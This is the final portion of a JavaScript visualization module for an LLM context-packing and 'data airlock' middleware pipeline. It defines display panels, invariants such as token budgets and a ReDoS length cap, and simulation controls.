        aria: 'Tokens injected into prompt context versus raw tool payload and airlock threshold',
      },
    },
    {
      title: 'SQLite Lossless Artifacts & Cache',
      table: {
        head: ['store', 'id / tool', 'size / state'],
        rows: [
          ...to.artifacts.map((a) => ({ cells: ['SQLite', a.id, `${a.tool} · ${a.rawTok} tok`], cls: 'warn' })),
          ...to.cache.map((c) => ({ cells: ['Cache', c.tool, `TTL 60s · ${c.returned} tok`], cls: 'good' })),
          ...to.failures.map((f) => ({ cells: ['FailMem', f.split('|')[0], 'blocked loop'], cls: 'bad' })),
        ].concat(to.artifacts.length + to.cache.length + to.failures.length === 0 ? [{ cells: ['empty', '-', '-'], cls: 'dim' }] : []),
      },
    },
    {
      title: 'Track 1 Invariants (packer + airlock)',
      formula:
        'H_prefix = SHA-256(S1 ‖ S2 ‖ S3)   [KV lock, EC-08]\n'
        + 'Budgets: S5_episodic ≤ 256 tok,  S6_WM ≤ 650 tok\n'
        + 'Airlock(y): tok(y) > T ⇒ SQLite(y) + map(~30 tok)\n'
        + 'Query: artifact.query(lines | jsonpath | regex)\n'
        + 'ReDoS cap: len ≤ 1024 B, NFA ≤ 256 KiB (CWE-1333)',
    },
    {
      title: 'Pipeline Audit Log',
      log: to.log.length ? to.log : [{ text: 'pipeline ready', cls: '' }],
    },
  ];
}

export default {
  title: 'Track 1 Middleware & Data Airlock Pipeline',
  camera: { pos: [-0.4, 2.2, 24.5], target: [-0.4, 0.2, 0], fov: 40 },
  legend: [
    ['green', 'S1..S3 KV-locked / cache hit / slice'],
    ['accent', 'Verifier / fs MCP'],
    ['cyan', 'Readonly Cache / artifact.query'],
    ['violet', 'MCP Gateway / request packet'],
    ['amber', 'nexus-airlock / SQLite vault'],
    ['orange', 'intercepted heavy raw payload'],
    ['red', 'Failure Memory / policy block'],
  ],
  modes: {
    label: 'Pipeline trace',
    value: 'full_turn',
    options: [
      { id: 'full_turn', label: 'Full Track 1 turn (all stages + Airlock)' },
      { id: 'airlock_stress', label: '3,420-tok build log + regex slicing' },
      { id: 'security_block', label: 'Adversarial blocks (EC-05 / ReDoS / policy)' },
    ],
  },
  params: [
    { id: 'threshold', label: 'Airlock threshold', min: 100, max: 1000, step: 50, value: 250, unit: 'tok' },
    { id: 'cacheOn', label: 'Readonly cache', min: 0, max: 1, step: 1, value: 1, format: (v) => (v ? 'on (60s)' : 'off') },
    { id: 'loopGuard', label: 'Failure memory', min: 0, max: 1, step: 1, value: 1, format: (v) => (v ? 'on' : 'off') },
  ],
  simulate,
  build,
  draw,
  panel,
};
